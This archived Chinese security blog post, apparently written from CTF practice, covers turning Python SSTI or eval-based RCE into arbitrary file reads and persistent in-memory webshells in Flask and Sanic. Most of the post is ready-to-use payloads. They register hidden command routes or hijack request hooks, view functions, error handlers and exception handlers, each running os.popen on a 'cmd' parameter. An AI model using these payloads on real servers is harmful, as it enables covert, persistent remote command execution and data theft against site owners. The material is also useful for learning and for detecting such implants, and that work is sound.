---
title: 一些python RCE利用&&内存马
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2024/10/18/python%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C&&%E5%86%85%E5%AD%98%E9%A9%AC
published_at: '2024-10-17'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 一些python rce利用&&内存马 有的时候会遇到 能ssti注入或者直接执行任意命令了 但是不出网同时没有回显 这个时候需要进一步操作的时候就比较麻烦 python内存马也不是一个很常见的东西 所以今天想着学习一下能任意命令执行的利用手段和内存马
  flaskstatic_folder 任意文件读取flask在初始...
license: 版权归原作者所有
content_hash: sha256:aebe8646822273d2df7c9cfbcfbd9a81a8e02e96ece30b58ec2224203728a547
---

> **原文标题**：一些python RCE利用&&内存马
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2024/10/18/python%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C&&%E5%86%85%E5%AD%98%E9%A9%AC>
> **发布日期**：2024-10-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 一些python rce利用&&内存马

> 有的时候会遇到 能ssti注入或者直接执行任意命令了 但是不出网同时没有回显 这个时候需要进一步操作的时候就比较麻烦
>
> python内存马也不是一个很常见的东西 所以今天想着学习一下能任意命令执行的利用手段和内存马

## flask

### static_folder 任意文件读取

flask在初始化的时候 会设置很多内部的属性

```python
def __init__(
        self,
        import_name: str,
        static_url_path: str | None = None,
        static_folder: str | os.PathLike | None = "static",
        static_host: str | None = None,
        host_matching: bool = False,
        subdomain_matching: bool = False,
        template_folder: str | os.PathLike | None = "templates",
        instance_path: str | None = None,
        instance_relative_config: bool = False,
        root_path: str | None = None,
    ):
    #还有一些其他的成员
self.config 用来存储配置  self.extensions 用来存储扩展的状态。
self.aborter 和 self.url_build_error_handlers 用来处理 HTTP 错误和 URL 构建错误。
self.teardown_appcontext_funcs 和 self.shell_context_processors 用来管理应用上下文和 shell 上下文。
self.blueprints 用来组织应用的模块化功能，self.url_map 管理路由规则。
self.url_map 储存了应用的路由信息
self.add_url_rule用来添加 URL 规则
```

注意到是这个

```
static_url_path: str | None = None 指定静态文件的 URL 路径（即浏览器中访问静态文件的路径）
static_folder 指定静态文件所在的文件夹路径
```

如果我们修改了相关的值 就可能会造成任意文件读取

不过在参数传递的时候 不可以使用=给这些东西赋值 需要使用setattr这个给他们赋值

```
setattr(app,'_static_folder','/')
```

![image-20241017143008062](./images/01.webp)

对应的ssti注入方式同理

```
name={{x.__init__.__globals__.__getitem__('__builtins__').__getitem__('exec')("setattr(__import__('sys').modules.__getitem__('__main__').__dict__.__getitem__('app'),'_static_folder','D:\Desktop')")}}
```

![image-20241017150659433](./images/02.webp)

### 路由注入

在app.url_map里面 我们可以直接获取当前已经注册的路由

![image-20241017161801111](./images/03.webp)

同时 self.add_url_rule 支持动态注册路由

```python
def add_url_rule(
    self,
    rule: str,
    endpoint: str | None = None,
    view_func: ft.RouteCallable | None = None,
    provide_automatic_options: bool | None = None,
    **options: t.Any,
) -> None:
    if endpoint is None:
        endpoint = _endpoint_from_view_func(view_func)  # type: ignore
    options["endpoint"] = endpoint
    methods = options.pop("methods", None)

    # if the methods are not given and the view_func object knows its
    # methods we can use that instead.  If neither exists, we go with
    # a tuple of only ``GET`` as default.
    if methods is None:
        methods = getattr(view_func, "methods", None) or ("GET",)
    if isinstance(methods, str):
        raise TypeError(
            "Allowed methods must be a list of strings, for"
            ' example: @app.route(..., methods=["POST"])'
        )
    methods = {item.upper() for item in methods}

    # Methods that should always be added
    required_methods = set(getattr(view_func, "required_methods", ()))

    # starting with Flask 0.8 the view_func object can disable and
    # force-enable the automatic options handling.
    if provide_automatic_options is None:
        provide_automatic_options = getattr(
            view_func, "provide_automatic_options", None
        )

    if provide_automatic_options is None:
        if "OPTIONS" not in methods:
            provide_automatic_options = True
            required_methods.add("OPTIONS")
        else:
            provide_automatic_options = False

    # Add the required methods now.
    methods |= required_methods

    rule = self.url_rule_class(rule, methods=methods, **options)
    rule.provide_automatic_options = provide_automatic_options  # type: ignore

    self.url_map.add(rule)
    if view_func is not None:
        old_func = self.view_functions.get(endpoint)
        if old_func is not None and old_func != view_func:
            raise AssertionError(
                "View function mapping is overwriting an existing"
                f" endpoint function: {endpoint}"
            )
        self.view_functions[endpoint] = view_func
```

要求参数是定义了路由名字 执行函数的名字 以及函数体

那么我们想注入内存马就只要执行

```py
app.add_url_rule('/shell', 'shell', lambda: '<pre>{0}</pre>'.format(__import__('os').popen(request.args.get('cmd')).read()))
```

这样就可以了。。。吗？

注入的时候会发现

![image-20241017173810284](./images/04.webp)

```
AssertionError: The setup method 'add_url_rule' can no longer be called on the application. It has already handled its first request, any changes will not be applied consistently.
Make sure all imports, decorators, functions, etc. needed to set up the application are done before running it.
```

在注册路由的时候 会要求这个网站必须在第一次请求之前注册这个路由 这样我们就不能直接注入进去

对应管理的变量是这个

![image-20241017174033056](./images/05.webp)

可以看到 每一次增加路由的时候都会判断

![image-20241017192756328](./images/06.webp)

不过 这个变量我们也是可以修改的

```
setattr(app,'_got_first_request','False')
```

不幸的是 这两个代码需要在一块执行 不然不能注入内存马

因为我们每一次请求过后 这个值就会变成true

```
cmd=exec("app._got_first_request=False;app.add_url_rule('/shell', 'shell', lambda: '<pre>{0}</pre>'.format(__import__('os').popen(request.args.get('cmd')).read()))")
```

> 我的测试代码这里用了eval 一次只能执行一个命令 所以我选择使用exec再包裹一层

成功注入

![image-20241017194852518](./images/07.webp)

对应的ssti注入payload如下

先要获取能命令执行的函数 然后获取_got_first_request 的值并且修改 然后执行就行

```
name={{x.__init__.__globals__.__getitem__('__builtins__').__getitem__('exec')("setattr(__import__('sys').modules.__getitem__('__main__').__dict__.__getitem__('app'),'_got_first_request',False);__import__('sys').modules.__getitem__('__main__').__dict__.__getitem__('app').add_url_rule('/shell', 'shell', lambda: '<pre>{0}</pre>'.format(__import__('os').popen(request.args.get('cmd')).read()))")}}
```

成功注入

### 内存马

#### 经典款

同上面

#### before && after request

新版本的flask已经不支持使用add_url_rule 在运行的时候添加路由了 需要一个其他的方式

##### before_request

![image-20241017213021617](./images/08.webp)

允许我们在请求执行之前完成处理

我们每次发起请求之前，就会调用这个方法，触发里面定义的函数

添加过程如下

```
self.before_request_funcs.setdefault(None, []).append(f)
```

调用了这个setdefault 往里面添加一个f 也就是我们的匿名函数 就能执行任意命令

```
eval("__import__('sys').modules['__main__'].__dict__['app'].before_request_funcs.setdefault(None,[]).append(lambda: '<pre>{0}</pre>'.format(__import__('os').popen(request.args.get('cmd')).read()")
```

![image-20241017213834596](./images/09.webp)

成功注入

![image-20241017213923705](./images/10.webp)

##### after_request

两个差不多 但是这里直接使用会出现问题

![image-20241017214252625](./images/11.webp)

因为这个需要一个返回值

参考这个注入<https://xz.aliyun.com/t/14421>

```
lambda resp: #传入参数
    CmdResp if request.args.get('cmd') and      #如果请求参数含有cmd则返回命令执行结果
    exec('
        global CmdResp;     #定义一个全局变量，方便获取
        CmdResp=make_response(os.popen(request.args.get(\'cmd\')).read())   #创建一个响应对象
    ')==None    #恒真
    else resp)  #如果请求参数没有cmd则正常返回
#这里的cmd参数名和CmdResp变量名都是可以改的，最好改成服务中不存在的变量名以免影响正常业务
```

ssti

```python
{{url_for.__globals__['__builtins__']['eval']("app.after_request_funcs.setdefault(None, []).append(lambda resp: CmdResp if request.args.get('cmd') and exec(\"global CmdResp;CmdResp=__import__(\'flask\').make_response(__import__(\'os\').popen(request.args.get(\'cmd\')).read())\")==None else resp)",{'request':url_for.__globals__['request'],'app':url_for.__globals__['current_app']})}}
```

#### endpoint

这个是函数和路由绑定的函数

![image-20241017215033709](./images/12.webp)

在 Flask 中，**`endpoint`** 是路由系统中的一个非常重要的概念，它代表了每个注册的 URL 路由的名称或标识符。`endpoint` 通过 Flask 的路由系统将 URL 和视图函数关联起来，可以用来构建 URL 或在应用程序的某些部分引用特定的视图函数。Flask 在为视图函数注册 URL 路由时，会自动将视图函数的名字作为该路由的 `endpoint`

参考No2Cat师傅

```
{{ url_for.__globals__['__builtins__']['exec'](
"
app.backup_func=app.view_functions['hello_endpoint'];
app.view_functions['hello_endpoint']=lambda : __import__('os').popen(reques
t.args.get('cmd')).read() if 'cmd' in request.args.keys() is not None else
app.backup_func()
",
{'request':url_for.__globals__['request'], 'app':url_for.__globals__['curre
nt_app']}) }}
app.view_functions['hello_endpoint']=lambda : __import__('os').popen(reques
t.args.get(request.args.get('cmd'))).read()
```

#### errorhandler

flask里面有一个函数errorhandler

![image-20241017220306198](./images/13.webp)

他定义了我们在不同错误之下flask的处理方法

利用

```
url_for.__globals__['current_app'].__dict__['error_handler_spec']
```

查看是否存在错误处理函数

注入404的内存马如下

```
{{ url_for.__globals__['__builtins__']['exec'](
"
app.backup_errfunc=app.error_handler_spec[None][404][app._get_exc_class_and
_code(404)[0]];
app.error_handler_spec[None][app._get_exc_class_and_code(404)[1]][app._get_
exc_class_and_code(404)[0]] = lambda c: __import__('os').popen(request.arg
s.get('cmd')).read() if 'cmd' in request.args.keys() else app.backup_errfun
c(c)
",
{'request':url_for.__globals__['request'], 'app':url_for.__globals__['curre
nt_app']}) }}
```

> 本地复现没成功 不知道哪里有点问题

#### url_value_preprocessor

```python
{{ url_for.__globals__['__builtins__']['eval'](
"
app.url_value_preprocessors[None].append(lambda ep, args : __import__('os')
.popen(request.args.get('cmd')) if 'cmd' in request.args.keys() else None)
",
{'request':url_for.__globals__['request'], 'app':url_for.__globals__['curre
nt_app']}) }}
```

#### teardown_request

```python
{{ url_for.__globals__['__builtins__']['eval'](
"
app.teardown_request_funcs.setdefault(None, []).append(lambda exc: __impor
t__('os').popen(request.args.get('cmd')) if 'cmd' in request.args.keys() el
se None)
",
{'request':url_for.__globals__['request'], 'ufg': url_for.__globals__, 'app':url_for.__globals__['current_app']}) }}
```

## sanic

> sanic这个框架还是我在国赛的时候接触到的

测试代码

```python
from sanic import Sanic
from sanic.response import json,text

app = Sanic("hello")

@app.route('/',methods=['GET','POST'])
async def hello(request):
    cmd = request.form.get('cmd')
    print(eval(cmd))

    return text("ok")

#
if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8000)
```

### add_route

首先注意到这个方法 sanic支持使用add_route添加路由

![image-20241018173054037](./images/14.webp)

可以构造一个匿名函数作为RouteHandler 内存马如下

```python
app.add_route(lambda request: __import__("os").popen(request.args.get("cmd")).read(),"/shell", methods=["GET"])
```

成功注入

![image-20241018175441002](./images/15.webp)

![image-20241018175453169](./images/16.webp)

> 找找还有没有其他好玩的

在初始化的时候 sanic 注册初始化很多的成员 举一部分

![image-20241018180452472](./images/17.webp)

注意到有一个router

### Router

里面储存了用于路由处理的 `Router` 对象 我们可以用

```
cmd=app.router.__dict__
```

打印一下

```json
{'_find_route': <function find_route at 0x000002465598DE50>, '_matchers': None, 'static_routes': {('',): <RouteGroup: path=/ len=1>}, 'dynamic_routes': {}, 'regex_routes': {}, 'name_index': {'hello.hello': <Route: name=hello.hello path=/>}, 'delimiter': '/', 'exception': <class 'sanic_routing.exceptions.NotFound'>, 'method_handler_exception': <class 'sanic_routing.exceptions.NoMethod'>, 'route_class': <class 'sanic_routing.route.Route'>, 'group_class': <class 'sanic_routing.group.RouteGroup'>, 'tree': <sanic_routing.tree.Tree object at 0x00000246558F5610>, 'finalized': True, 'stacking': False, 'ctx': namespace(app=Sanic(name="hello")), 'cascade_not_found': False, 'regex_types': {'strorempty': (<class 'str'>, re.compile('^[^/]*$'), <class 'sanic_routing.patterns.ParamInfo'>), 'str': (<function nonemptystr at 0x0000024654DB9430>, re.compile('^[^/]+$'), <class 'sanic_routing.patterns.ParamInfo'>), 'ext': (<function ext at 0x0000024654DB9550>, re.compile('^[^/]+\\.[a-z0-9](?:[a-z0-9\\.]*[a-z0-9])?$'), <class 'sanic_routing.patterns.ExtParamInfo'>), 'slug': (<function slug at 0x0000024654DB94C0>, re.compile('^[a-z0-9]+(?:-[a-z0-9]+)*$'), <class 'sanic_routing.patterns.ParamInfo'>), 'alpha': (<function alpha at 0x0000024654D7A4C0>, re.compile('^[A-Za-z]+$'), <class 'sanic_routing.patterns.ParamInfo'>), 'path': (<class 'str'>, re.compile('^[^/]?.*?$'), <class 'sanic_routing.patterns.ParamInfo'>), 'float': (<class 'float'>, re.compile('^-?(?:\\d+(?:\\.\\d*)?|\\.\\d+)$'), <class 'sanic_routing.patterns.ParamInfo'>), 'int': (<class 'int'>, re.compile('^-?\\d+$'), <class 'sanic_routing.patterns.ParamInfo'>), 'ymd': (<function parse_date at 0x0000024654D7A430>, re.compile('^([12]\\d{3}-(0[1-9]|1[0-2])-(0[1-9]|[12]\\d|3[01]))$'), <class 'sanic_routing.patterns.ParamInfo'>), 'uuid': (<class 'uuid.UUID'>, re.compile('^[A-Fa-f0-9]{8}-[A-Fa-f0-9]{4}-[A-Fa-f0-9]{4}-[A-Fa-f0-9]{4}-[A-Fa-f0-9]{12}$'), <class 'sanic_routing.patterns.ParamInfo'>)}, 'find_route_src': "def find_route(path, method, router, basket, extra):\n    parts = tuple(path[1:].split(router.delimiter))\n    try:\n        group = router.static_routes[parts]\n        basket['__raw_path__'] = path\n        return group, basket\n    except KeyError:\n        pass\n    raise NotFound\n"}
```

比较有意思的是这些成员

### exception

我们可以用过定义相关的exception handler 来捕获错误 同样的道理 我也可以构造一个匿名函数注入

```python
app.exception(Exception)(lambda request, exception: __import__("sanic").response.text(__import__("os").popen(request.args.get("cmd")).read()))
```

成功注入

![image-20241018183816220](./images/18.webp)

控制错误的类还有Error 也可以完成

```
app.exception(NotFound)(lambda request, exception: __import__("sanic").response.text(__import__("os").popen(request.args.get("cmd")).read()))
```

成功注入

![image-20241018184117885](./images/19.webp)

> 感觉很多时候这些trick都没什么用 但是感觉很好玩 也许pickle反序列化的时候可以用上玩玩？

## 参考

> [从CISCN2024的sanic引发对python“原型链”的污染挖掘 - 先知社区 (aliyun.com)](https://xz.aliyun.com/t/14620?time__1311=GqAhYK0KBK8D/D0ltdGQGCjYl76tIteD)
>
> [新版FLASK下python内存马的研究 - gxngxngxn - 博客园 (cnblogs.com)](https://www.cnblogs.com/gxngxngxn/p/18181936)
>
> [知识星球 (zsxq.com)](https://wx.zsxq.com/group/2212251881/topic/5122415184524524)
